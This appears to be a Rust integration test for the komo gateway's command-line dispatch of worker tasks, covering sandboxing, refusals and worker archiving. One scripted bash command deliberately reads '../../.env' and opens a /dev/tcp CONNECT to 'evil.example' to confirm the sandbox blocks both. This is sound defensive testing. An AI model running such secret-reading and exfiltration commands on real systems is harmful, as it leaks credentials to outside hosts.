//! `komo worker start`（`docs/lean.md` §2.2、§6.5）：模型在脚本的 shell 里跑**真的 `komo` 命令行**派 worker，
//! 命令靠 `KOMO_SESSION` / `KOMO_RUN` / `KOMO_CALL` 表明调用方（bash 工具注入，Gateway 靠 `KOMO_HOME`
//! 里的发现文件找到）。worker 交回结果、worker 里不许再派 worker、不是当前 Run 的调用被拒。
//!
//! 真数据目录、真 `service::start`、真子进程；模型是按输入分流的脚本。

use std::sync::{Arc, Mutex};
use std::time::Duration;

use komo_gateway::service::test_support::driver_stream::{
    DriverStream, open_session, say, wait_keyed,
};
use komo_gateway::service::test_support::harness::{GatewayBuilder, call_round, text_round};
use komo_kernel::traits::{LlmClient, TurnDriver};
use komo_kernel::types::model::TokenUsage;
use komo_kernel::types::turn::{LlmError, Round, RoundInput, TurnRequest};

/// 按这一段最后一条用户输入分流：
///
/// - `派：<任务>` → 调 `bash` 跑 `komo worker start`（任务从 stdin 给，以 `SUB` 开头好认），再念出工具结果；
/// - `SUB2…` → 子任务里又想派 worker：同样跑 `komo worker start`，工具结果记进 `seen`；
/// - `SUB…` → 子任务做完：回答末行写状态；
/// - `答：<句柄>` → 调 `bash` 跑 `komo intervention answer <句柄> resolve`，工具结果记进 `seen`；
/// - `[后台任务…` → 记下交回的结果，回"收到"；
/// - 其他 → 原样回一句。
struct WorkerLlm {
    events: Mutex<Vec<String>>,
    seen: Arc<Mutex<Vec<String>>>,
}

impl WorkerLlm {
    fn new() -> Arc<Self> {
        Arc::new(Self {
            events: Mutex::new(Vec::new()),
            seen: Arc::default(),
        })
    }
}

fn last_user_text(req: &TurnRequest) -> String {
    req.messages
        .iter()
        .rev()
        .find(|message| message.role == komo_kernel::types::turn::Role::User)
        .and_then(|message| message.text.clone())
        .unwrap_or_default()
}

fn start_command(prompt: &str) -> serde_json::Value {
    let exe = env!("CARGO_BIN_EXE_komo");
    serde_json::json!({
        "command": format!("{exe} worker start --title 子任务 <<'EOF'\n{prompt}\nEOF")
    })
}

#[async_trait::async_trait]
impl LlmClient for WorkerLlm {
    async fn begin_turn(&self, req: TurnRequest) -> Result<Box<dyn TurnDriver>, LlmError> {
        let input = last_user_text(&req);
        let script = if input.starts_with("[后台任务") {
            self.events.lock().unwrap().push(input);
            Script::Reply("收到".into())
        } else if let Some(gate) = input.strip_prefix("CODE ") {
            // 写代码的 worker：等测试看完"正在做什么"再动手，改一个文件提交，另留一个没提交的。
            assert!(input.contains("【工作区】"), "{input}");
            let gate = gate.lines().next().unwrap_or_default();
            Script::Call(
                "bash",
                serde_json::json!({
                    "description": "改问候语",
                    "command": format!(
                        "while [ ! -e .git/{gate} ]; do sleep 0.1; done; echo 你好 > hello.txt; \
                         git commit -qam 改问候语; echo 草稿 > draft.txt; \
                         cat ../../.env; \
                         (exec 3<>/dev/tcp/127.0.0.1/3128 && \
                         printf 'CONNECT evil.example:443 HTTP/1.1\\r\\n\\r\\n' >&3 && cat <&3); pwd"
                    ),
                }),
            )
        } else if let Some(dirs) = input.strip_prefix("仓：") {
            let exe = env!("CARGO_BIN_EXE_komo");
            let (repo, gate) = dirs.split_once(' ').expect("仓库与闸门");
            // 沙箱开着时不给 `--worktree` 也是一份自己的副本。
            Script::Call(
                "bash",
                serde_json::json!({
                    "command": format!(
                        "cd {repo} && {exe} worker start --title 改代码 --cwd . --worktree <<'EOF'\nCODE {gate}\nEOF"
                    )
                }),
            )
        } else if input.starts_with("SUB2") {
            Script::Call("bash", start_command("SUB3 孙任务"))
        } else if input.starts_with("SUB") {
            Script::Reply("做完了\n状态：完成".into())
        } else if let Some(handle) = input.strip_prefix("答：") {
            let exe = env!("CARGO_BIN_EXE_komo");
            Script::Call(
                "bash",
                serde_json::json!({ "command": format!("{exe} intervention answer {handle} resolve") }),
            )
        } else if let Some(task) = input.strip_prefix("派：") {
            Script::Call("bash", start_command(task))
        } else {
            Script::Reply(input)
        };
        Ok(Box::new(ScriptDriver {
            script,
            seen: Arc::clone(&self.seen),
        }))
    }
}

enum Script {
    Reply(String),
    Call(&'static str, serde_json::Value),
}

struct ScriptDriver {
    script: Script,
    seen: Arc<Mutex<Vec<String>>>,
}

#[async_trait::async_trait]
impl TurnDriver for ScriptDriver {
    async fn next(&mut self, input: RoundInput) -> Result<Round, LlmError> {
        match (&self.script, input) {
            (Script::Reply(text), _) => text_round(1, text),
            (Script::Call(tool, args), RoundInput::First) => {
                call_round(1, &format!("pc-{tool}"), tool, args.clone())
            }
            (Script::Call(..), RoundInput::ToolResults { results, .. }) => {
                let text = results
                    .first()
                    .map(|result| result.content.clone())
                    .unwrap_or_default();
                self.seen.lock().unwrap().push(text.clone());
                text_round(2, &text)
            }
        }
    }

    fn usage(&self) -> TokenUsage {
        TokenUsage::default()
    }
}

async fn start(llm: &Arc<WorkerLlm>) -> komo_gateway::service::test_support::harness::TestGateway {
    start_with(llm, "").await
}

async fn start_with(
    llm: &Arc<WorkerLlm>,
    extra: &str,
) -> komo_gateway::service::test_support::harness::TestGateway {
    let config = komo_gateway::service::test_support::harness::config_toml(extra);
    GatewayBuilder::new(&config)
        .llm(Arc::clone(llm) as Arc<dyn LlmClient>)
        .stream(DriverStream::new(Arc::clone(llm) as Arc<dyn LlmClient>))
        .start()
        .await
}

/// 命令行派出 worker：回执带短号，worker 在自己的会话里做完，结果以 `[后台任务 …]` 交回派它的会话。
#[tokio::test]
async fn a_worker_started_from_the_command_line_reports_back_to_the_session() {
    let llm = WorkerLlm::new();
    let mut gateway = start(&llm).await;
    let session = open_session(&gateway).await;

    // worker 很快就交回，可能赶在派它的这一轮收尾之前（交回是插话，并进这一轮），所以 `say` 回的未必是
    // 回执；回执看这一轮里 bash 调用的结果。
    say(&gateway, &session, "dispatch", "派：SUB 查空调").await;
    let events = gateway.events(&session).await;
    let previews: Vec<String> = events
        .iter()
        .filter_map(|event| match &event.payload {
            komo_kernel::events::EventPayload::ToolResult(result) => result.preview.clone(),
            _ => None,
        })
        .collect();
    let receipt = previews
        .iter()
        .find(|text| text.contains("已派出 #"))
        .unwrap_or_else(|| panic!("没有派出回执：{previews:#?}"));
    assert!(receipt.contains("handle="), "第二行是机读的句柄：{receipt}");

    wait_keyed(&gateway, "task-result:", Duration::from_secs(20)).await;
    let events = llm.events.lock().unwrap().clone();
    assert_eq!(events.len(), 1, "{events:#?}");
    assert!(events[0].starts_with("[后台任务 #"), "{}", events[0]);
    assert!(events[0].contains("做完了"), "{}", events[0]);

    gateway.stop().await;
}

/// 派一个 worker 去指定的仓库改代码：它在自己的工作区里干活，跑着时回执说得出在做什么，`worker status`
/// 列出改了哪些文件，原来的检出一个字没动，提交取回了原仓库的分支。
#[tokio::test]
async fn a_coding_worker_changes_its_own_worktree_of_the_given_repository() {
    code_in_a_worktree(false).await;
}

/// 同一件事在沙箱里（`docs/sandbox.md`）：看不到数据目录里的密钥，名单外的网站连不上。没有 bwrap 的机器跳过。
#[tokio::test]
async fn a_sandboxed_coding_worker_delivers_the_same_and_sees_no_secrets() {
    let dir = tempfile::tempdir().unwrap();
    let data_dir = dir.path().to_path_buf();
    let jails = komo_tools::jail::Jails::new(move || komo_tools::jail::JailSettings {
        enabled: true,
        data_dir: data_dir.clone(),
        memory_mib: 0,
        cpus: 0,
    });
    if let Err(error) = jails.check().await {
        eprintln!("跳过：{error}");
        return;
    }
    let komo = std::path::PathBuf::from(env!("CARGO_BIN_EXE_komo"));
    komo_tools::jail::TEST_HELPER.get_or_init(|| komo);
    code_in_a_worktree(true).await;
}

async fn code_in_a_worktree(sandboxed: bool) {
    let dir = tempfile::tempdir().unwrap();
    let repo = dir.path().join("repo");
    std::fs::create_dir(&repo).unwrap();
    let git = |args: &[&str]| {
        let output = std::process::Command::new("git")
            .arg("-C")
            .arg(&repo)
            .args(["-c", "user.name=t", "-c", "user.email=t@example.com"])
            .args(args)
            .output()
            .unwrap();
        assert!(output.status.success(), "{args:?}: {output:?}");
        String::from_utf8(output.stdout).unwrap()
    };
    git(&["init", "-q"]);
    std::fs::write(repo.join("hello.txt"), "hi\n").unwrap();
    git(&["add", "."]);
    git(&["commit", "-qm", "初始"]);

    let llm = WorkerLlm::new();
    let extra =
        format!("[execution]\ntask_sandbox = {sandboxed}\ntask_memory_mib = 0\ntask_cpus = 0\n");
    let mut gateway = start_with(&llm, &extra).await;
    let session = open_session(&gateway).await;
    let ask = format!("仓：{} gate", repo.display());
    let receipt = say(&gateway, &session, "dispatch", &ask).await;
    assert!(receipt.contains("独立工作区"), "{receipt}");

    let receipts = format!("/v1/sessions/{session}/receipts");
    let mut handle = String::new();
    for _ in 0..200 {
        let (_, body) = gateway.get_json(&receipts).await;
        if body["receipts"][0]["task"]["doing"] == "改问候语" {
            handle = body["receipts"][0]["target"].as_str().unwrap().to_owned();
            break;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
    assert!(!handle.is_empty(), "回执没说 worker 在做什么");
    let mut copies = std::fs::read_dir(gateway.home.join("worktrees")).unwrap();
    let copy = copies
        .find_map(|entry| Some(entry.ok()?.path()).filter(|path| path.join(".git").exists()))
        .unwrap();
    std::fs::write(copy.join(".git/gate"), "").unwrap();
    wait_keyed(&gateway, "task-result:", Duration::from_secs(20)).await;

    let (ok, text) = run_cli(&gateway, &["worker", "status", &handle]).await;
    assert!(ok, "{text}");
    assert!(text.contains("分支 komo/w-"), "{text}");
    assert!(
        text.contains("1 个提交，2 个文件 +1 -1，1 个文件没提交"),
        "{text}"
    );
    assert!(text.contains("+1 -1 hello.txt"), "{text}");
    assert!(text.contains("新文件 draft.txt"), "{text}");

    assert_eq!(
        std::fs::read_to_string(repo.join("hello.txt")).unwrap(),
        "hi\n"
    );
    assert_eq!(git(&["status", "--porcelain"]), "");
    let branch = format!("komo/{}", copy.file_name().unwrap().to_str().unwrap());
    assert_eq!(git(&["show", &format!("{branch}:hello.txt")]), "你好\n");
    if sandboxed {
        let seen = llm.seen.lock().unwrap().join("\n");
        assert!(seen.contains("403 Forbidden"), "{seen}");
        assert!(seen.contains("task_hosts"), "{seen}");
        assert!(!seen.contains("KOMO_LLM_API_KEY"), "{seen}");
    }
    gateway.stop().await;
}

/// worker 里不许再派 worker：命令行的报错写明为什么。
#[tokio::test]
async fn a_worker_cannot_start_another_worker_from_the_command_line() {
    let llm = WorkerLlm::new();
    let mut gateway = start(&llm).await;
    let session = open_session(&gateway).await;

    say(&gateway, &session, "dispatch", "派：SUB2 想再派一个").await;
    wait_keyed(&gateway, "task-result:", Duration::from_secs(20)).await;
    let seen = llm.seen.lock().unwrap().clone();
    assert!(
        seen.iter().any(|text| text.contains("不能再派任务")),
        "子任务里的命令该被拒并说明：{seen:#?}"
    );

    gateway.stop().await;
}

/// 不是当前 Run 的调用被拒（后台留下的进程、伪造的 `KOMO_RUN`）：什么都没派出。
#[tokio::test]
async fn a_command_from_a_run_that_is_not_current_is_refused_over_http() {
    let llm = WorkerLlm::new();
    let mut gateway = start(&llm).await;
    let session = open_session(&gateway).await;

    let (status, body) = gateway
        .post_json(
            "/v1/tasks",
            serde_json::json!({
                "caller": { "session": session, "run": "424242" },
                "request_key": "cli:424242:x",
                "title": "t",
                "prompt": "SUB x",
            }),
        )
        .await;
    assert_eq!(status, 403, "{body}");
    assert!(body.to_string().contains("Run 已结束"), "{body}");
    // `/v1/tasks` 列出所有会话：这里只有派它的那个普通会话，没有派出的任务。
    let (_, tasks) = gateway.get_json("/v1/tasks").await;
    let listed = tasks["tasks"].as_array().unwrap();
    assert!(
        listed.iter().all(|task| task["source"] == "conversation"),
        "没有任何派出的任务：{tasks}"
    );
    assert_eq!(listed.len(), 1, "{tasks}");

    gateway.stop().await;
}

/// 介入的答复只能由人给出：模型在 Run 的 shell 里跑 `komo intervention answer`，CLI 带上
/// `KOMO_SESSION` / `KOMO_RUN`，Gateway 拒绝并写明该怎么办（与 `item answer` 一样，`docs/lean.md` §7.6）。
#[tokio::test]
async fn an_intervention_answer_from_the_command_line_inside_a_run_is_refused() {
    let llm = WorkerLlm::new();
    let mut gateway = start(&llm).await;
    let session = open_session(&gateway).await;

    say(&gateway, &session, "answer", "答：424242").await;
    let seen = llm.seen.lock().unwrap().clone();
    assert!(
        seen.iter().any(|text| text.contains("只能由用户给出")),
        "Run 里答介入该被拒并说明：{seen:#?}"
    );

    gateway.stop().await;
}

/// 终端里跑 `komo worker …`（`KOMO_HOME` 找到 Gateway，不在 Run 里）。
async fn run_cli(
    gateway: &komo_gateway::service::test_support::harness::TestGateway,
    args: &[&str],
) -> (bool, String) {
    let output = tokio::process::Command::new(env!("CARGO_BIN_EXE_komo"))
        .env("KOMO_HOME", gateway.home.clone())
        .env_remove("KOMO_SESSION")
        .env_remove("KOMO_RUN")
        .env_remove("KOMO_CALL")
        .args(args)
        .output()
        .await
        .expect("执行 komo CLI");
    let text = format!(
        "{}{}",
        String::from_utf8_lossy(&output.stdout),
        String::from_utf8_lossy(&output.stderr)
    );
    (output.status.success(), text)
}

async fn task_rows(
    gateway: &komo_gateway::service::test_support::harness::TestGateway,
    all: bool,
) -> Vec<serde_json::Value> {
    let path = if all {
        "/v1/tasks?all=true"
    } else {
        "/v1/tasks"
    };
    let (_, body) = gateway.get_json(path).await;
    body["tasks"].as_array().cloned().unwrap_or_default()
}

/// 命令行归档、取消归档、删除一个交回了的 worker：归档后默认清单不见、`--all` 里是已归档；删除后
/// 只有 `--all` 看得到（已删除）；拿回来回到清单。对话、主对话、找不到的短号都给准确的报错。
#[tokio::test]
async fn workers_are_archived_unarchived_and_deleted_from_the_command_line() {
    let llm = WorkerLlm::new();
    let mut gateway = start(&llm).await;
    // 一段普通对话（下面用来试「不是 worker」）；worker 从主对话派，归默认 bot。
    let _chat = open_session(&gateway).await;
    let (_, home) = gateway.get_json("/v1/home-session").await;
    let home_id = home["session"].as_str().unwrap().to_owned();
    say(&gateway, &home_id, "dispatch", "派：SUB 查空调").await;
    wait_keyed(&gateway, "task-result:", Duration::from_secs(20)).await;

    let worker = task_rows(&gateway, false)
        .await
        .into_iter()
        .find(|task| task["source"] == "dispatched")
        .expect("派出的 worker");
    let handle = worker["handle"].as_str().unwrap().to_owned();
    let hashed = format!("#{handle}");
    let (_, bots) = gateway.get_json("/v1/bots").await;
    let archived_path = format!(
        "/v1/bots/{}/archived-workers",
        bots["bots"][0]["id"].as_str().expect("有一个 bot")
    );
    let state_of = |rows: &[serde_json::Value]| {
        rows.iter()
            .find(|task| task["handle"] == handle.as_str())
            .map(|task| task["state"].as_str().unwrap_or_default().to_owned())
    };

    let (ok, text) = run_cli(&gateway, &["worker", "archive", &hashed]).await;
    assert!(ok, "{text}");
    assert!(text.contains("已归档"), "{text}");
    assert_eq!(state_of(&task_rows(&gateway, false).await), None);
    assert_eq!(
        state_of(&task_rows(&gateway, true).await).as_deref(),
        Some("archived")
    );
    let (_, archived) = gateway.get_json(&archived_path).await;
    assert!(
        archived["tasks"]
            .as_array()
            .is_some_and(|rows| rows.iter().any(|task| task["handle"] == handle.as_str())),
        "归档的在已归档里：{archived}"
    );

    let (ok, text) = run_cli(&gateway, &["worker", "unarchive", &handle]).await;
    assert!(ok, "{text}");
    assert!(text.contains("已取消归档"), "{text}");
    assert!(state_of(&task_rows(&gateway, false).await).is_some());

    let (ok, text) = run_cli(&gateway, &["worker", "delete", &handle]).await;
    assert!(ok, "{text}");
    assert!(text.contains("已删除"), "{text}");
    assert_eq!(state_of(&task_rows(&gateway, false).await), None);
    assert_eq!(
        state_of(&task_rows(&gateway, true).await).as_deref(),
        Some("deleted")
    );
    let (ok, text) = run_cli(&gateway, &["worker", "list", "--all"]).await;
    assert!(ok && text.contains("已删除"), "{text}");
    let (_, archived) = gateway.get_json(&archived_path).await;
    assert!(
        archived["tasks"]
            .as_array()
            .is_none_or(|rows| rows.iter().all(|task| task["handle"] != handle.as_str())),
        "删除了的不在已归档里：{archived}"
    );

    // 对话不是 worker。
    let chat = task_rows(&gateway, true)
        .await
        .into_iter()
        .find(|task| task["source"] == "conversation")
        .expect("普通对话");
    let chat_handle = chat["handle"].as_str().unwrap().to_owned();
    let (ok, text) = run_cli(&gateway, &["worker", "archive", &chat_handle]).await;
    assert!(!ok, "{text}");
    assert!(
        text.contains("归档不了") && text.contains("是对话，不是 worker"),
        "{text}"
    );

    // 主对话（会话 id）也不是。
    for verb in ["archive", "delete"] {
        let (ok, text) = run_cli(&gateway, &["worker", verb, &home_id]).await;
        assert!(!ok, "{text}");
        assert!(text.contains("是主对话，不是 worker"), "{verb}: {text}");
    }

    let (ok, text) = run_cli(&gateway, &["worker", "unarchive", "zzzzzz"]).await;
    assert!(!ok, "{text}");
    assert!(text.contains("找不到 worker #zzzzzz"), "{text}");

    gateway.stop().await;
}
